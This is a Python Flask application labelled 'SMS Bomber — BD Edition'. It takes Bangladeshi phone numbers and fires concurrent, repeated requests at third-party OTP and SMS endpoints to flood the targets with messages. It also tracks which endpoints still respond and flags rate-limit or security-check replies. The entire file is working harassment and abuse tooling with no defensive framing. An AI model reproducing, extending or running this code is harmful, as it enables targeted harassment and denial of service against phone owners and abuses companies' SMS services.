# -*- coding: utf-8 -*-
"""SMS Bomber — BD Edition  (Flask panel + async engine)"""

import json
import os
import random
import re
import string
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

import requests
from flask import Flask, jsonify, render_template, request

from providers import PROVIDERS

requests.packages.urllib3.disable_warnings()

APP_DIR = os.path.dirname(os.path.abspath(__file__))
STATS_FILE = os.path.join(APP_DIR, "health.json")

app = Flask(__name__)

# --------------------------------------------------------------------------
# phone helpers
# --------------------------------------------------------------------------

def norm_number(raw):
    """Return dict of formats for a BD mobile number, or None if invalid."""
    if not raw:
        return None
    digits = re.sub(r"\D", "", str(raw))
    if digits.startswith("880"):
        digits = digits[3:]
    elif digits.startswith("88"):
        digits = digits[2:]
    if len(digits) == 10 and digits.startswith("1"):
        pass
    elif len(digits) == 11 and digits.startswith("01"):
        digits = digits[1:]
    else:
        return None
    if len(digits) != 10 or not digits.startswith("1"):
        return None
    c = digits
    return {
        "raw": str(raw).strip(),
        "c": c,
        "p0": "0" + c,
        "p88": "88" + c,
        "p880": "880" + c,
        "plus88": "+88" + c,
        "plus880": "+880" + c,
        "intl": "+88-" + c,
        "rnd6": "".join(random.choices(string.ascii_lowercase, k=6)),
        "rnd5": "".join(random.choices(string.digits, k=5)),
    }


PLACEHOLDERS = ["plus880", "plus88", "intl", "p880", "p88", "p0", "c", "rnd6", "rnd5"]


def render(obj, fmt):
    if isinstance(obj, str):
        out = obj
        for key in PLACEHOLDERS:
            out = out.replace("$" + key, str(fmt[key]))
        return out
    if isinstance(obj, dict):
        return {render(k, fmt): render(v, fmt) for k, v in obj.items()}
    if isinstance(obj, list):
        return [render(v, fmt) for v in obj]
    return obj


# --------------------------------------------------------------------------
# health stats (which endpoints are alive right now)
# --------------------------------------------------------------------------

def load_health():
    try:
        with open(STATS_FILE) as f:
            return json.load(f)
    except Exception:
        return {}


health = load_health()
health_lock = threading.Lock()


def mark_health(pid, ok, code, ms):
    with health_lock:
        h = health.setdefault(pid, {"ok": 0, "fail": 0, "last": None, "code": None, "ms": None})
        if ok:
            h["ok"] += 1
        else:
            h["fail"] += 1
        h["last"] = datetime.now().strftime("%H:%M:%S")
        h["code"] = code
        h["ms"] = ms
        try:
            with open(STATS_FILE, "w") as f:
                json.dump(health, f)
        except Exception:
            pass


# --------------------------------------------------------------------------
# job engine
# --------------------------------------------------------------------------

class Job:
    def __init__(self):
        self.lock = threading.Lock()
        self.reset()

    def reset(self):
        self.events = []
        self.seq = 0
        self.total = 0
        self.done = 0
        self.sent = 0
        self.failed = 0
        self.running = False
        self.stop_flag = threading.Event()
        self.started_at = None
        self.finished_at = None
        self.current = ""
        self.plan = 0

    def log(self, **kw):
        with self.lock:
            self.seq += 1
            kw["seq"] = self.seq
            kw["t"] = datetime.now().strftime("%H:%M:%S")
            self.events.append(kw)
            if len(self.events) > 4000:
                self.events = self.events[-3000:]


JOB = Job()
_run_lock = threading.Lock()


def send_one(prov, fmt, timeout=12):
    url = render(prov["url"], fmt)
    headers = render(prov.get("h") or {}, fmt)
    body = render(prov.get("b"), fmt) if prov.get("b") is not None else None
    params = render(prov.get("params") or {}, fmt)
    kind = prov.get("kind", "json")

    kwargs = {"headers": headers, "timeout": timeout, "verify": False, "allow_redirects": True}
    if params:
        kwargs["params"] = params
    if body is not None:
        if kind == "json":
            kwargs["json"] = body
        elif kind == "data":
            ct = (headers.get("content-type") or headers.get("Content-Type") or "").lower()
            if "json" in ct:
                kwargs["data"] = json.dumps(body)
            else:
                kwargs["data"] = body
    t0 = time.time()
    r = requests.request(prov["m"], url, **kwargs)
    ms = int((time.time() - t0) * 1000)
    code = r.status_code
    snippet = (r.text or "").replace("\n", " ")[:160]
    ok = 200 <= code < 300
    verdict = "sent" if ok else "fail"
    if ok:
        low = (r.text or "").lower()
        for k in ("invalid", "already registered", "not sent", "failed", "failure",
                  "security check", "not allowed", "access denied", "try again",
                  "limit", "not exist"):
            if k in low:
                verdict = "soft"
                break
    return ok, code, snippet, ms, verdict


def worker(task):
    prov, fmt, rnd = task
    if JOB.stop_flag.is_set():
        return
    # global pacing
    with _run_lock:
        gap = JOB.gap
        wait = JOB.next_at - time.time()
        if wait > 0:
            time.sleep(min(wait, 2.0))
        JOB.next_at = max(time.time(), JOB.next_at) + gap

    name = prov["name"]
    try:
        ok, code, snippet, ms, verdict = send_one(prov, fmt)
        with JOB.lock:
            JOB.done += 1
        if ok:
            JOB.sent += 1
        else:
            JOB.failed += 1
        mark_health(prov["id"], ok, code, ms)
        JOB.log(kind="hit", p=prov["id"], name=name, num=fmt["p0"], round=rnd,
                code=code, ok=ok, ms=ms, msg=snippet[:120], src=prov.get("src", ""),
                verdict=verdict)
    except Exception as e:
        with JOB.lock:
            JOB.done += 1
        JOB.failed += 1
        mark_health(prov["id"], False, 0, 0)
        JOB.log(kind="hit", p=prov["id"], name=name, num=fmt["p0"], round=rnd,
                code=0, ok=False, ms=0, msg=str(e)[:120], src=prov.get("src", ""),
                verdict="fail")


def run_job(numbers, rounds, workers, gap, ids):
    providers = [p for p in PROVIDERS if not ids or p["id"] in ids]
    tasks = []
    for fi, fmt in enumerate(numbers):
        for rnd in range(1, rounds + 1):
            for p in providers:
                tasks.append((p, fmt, rnd))

    JOB.plan = len(tasks)
    JOB.running = True
    JOB.current = "%d numbers × %d APIs × %d round(s) = %d requests" % (
        len(numbers), len(providers), rounds, len(tasks))
    JOB.log(kind="info", msg="Job started — " + JOB.current)

    with ThreadPoolExecutor(max_workers=max(1, workers)) as ex:
        for t in tasks:
            if JOB.stop_flag.is_set():
                break
            ex.submit(worker, t)
        while not JOB.stop_flag.is_set():
            time.sleep(0.2)
            with JOB.lock:
                if JOB.done >= JOB.plan:
                    break
        if JOB.stop_flag.is_set():
            JOB.log(kind="info", msg="Stopped by user.")

    JOB.running = False
    JOB.finished_at = time.time()
    JOB.log(kind="done", msg="Finished — sent %d / failed %d of %d" % (JOB.sent, JOB.failed, JOB.plan))


# --------------------------------------------------------------------------
# routes
# --------------------------------------------------------------------------

@app.route("/")
def index():
    return render_template("index.html")


@app.route("/api/providers")
def api_providers():
    out = []
    h = load_health()
    for p in PROVIDERS:
        st = h.get(p["id"], {})
        out.append({
            "id": p["id"], "name": p["name"], "m": p["m"],
            "host": re.sub(r"^https?://([^/]+).*$", r"\1", p["url"]),
            "src": p.get("src", ""), "tags": p.get("tags", ""),
            "ok": st.get("ok", 0), "fail": st.get("fail", 0),
            "code": st.get("code"), "last": st.get("last"),
        })
    return jsonify({"providers": out, "total": len(out)})


@app.route("/api/start", methods=["POST"])
def api_start():
    data = request.get_json(force=True, silent=True) or {}
    raw_list = data.get("numbers") or []
    if isinstance(raw_list, str):
        raw_list = re.split(r"[\s,;]+", raw_list)
    rounds = max(1, min(int(data.get("rounds") or 1), 30))
    workers = max(1, min(int(data.get("workers") or 12), 100))
    gap = max(0.0, min(float(data.get("gap") or 0), 5.0))
    ids = data.get("ids") or []

    nums, bad = [], []
    seen = set()
    for r in raw_list:
        if not str(r).strip():
            continue
        fmt = norm_number(r)
        if fmt is None:
            bad.append(str(r).strip())
        elif fmt["p0"] not in seen:
            seen.add(fmt["p0"])
            nums.append(fmt)

    if not nums:
        return jsonify({"ok": False, "error": "No valid BD numbers. Use format 01XXXXXXXXX (e.g. 01887745802).",
                        "bad": bad[:20]})
    if JOB.running:
        return jsonify({"ok": False, "error": "A job is already running."})

    JOB.reset()
    JOB.gap = gap
    JOB.next_at = time.time()
    JOB.started_at = time.time()
    JOB.bad = bad
    threading.Thread(target=run_job, args=(nums, rounds, workers, gap, ids), daemon=True).start()
    return jsonify({"ok": True, "numbers": [n["p0"] for n in nums], "bad": bad})


@app.route("/api/stop", methods=["POST"])
def api_stop():
    JOB.stop_flag.set()
    return jsonify({"ok": True, "running": JOB.running})


@app.route("/api/state")
def api_state():
    since = int(request.args.get("since") or 0)
    with JOB.lock:
        ev = [e for e in JOB.events if e["seq"] > since]
        payload = {
            "seq": JOB.seq,
            "events": ev,
            "total": JOB.total,
            "done": JOB.done,
            "sent": JOB.sent,
            "failed": JOB.failed,
            "plan": JOB.plan,
            "running": JOB.running,
            "current": JOB.current,
            "elapsed": int(time.time() - JOB.started_at) if JOB.started_at else 0,
        }
    return jsonify(payload)


@app.route("/api/reset", methods=["POST"])
def api_reset():
    global health
    if not JOB.running:
        JOB.reset()
    with health_lock:
        health = {}
        try:
            if os.path.exists(STATS_FILE):
                os.remove(STATS_FILE)
        except Exception:
            pass
    return jsonify({"ok": True})


if __name__ == "__main__":
    print("  SMS BOMBER — BD EDITION  |  %d endpoints loaded" % len(PROVIDERS))
    print("  open http://127.0.0.1:5055")
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5055)), threaded=True, debug=False)
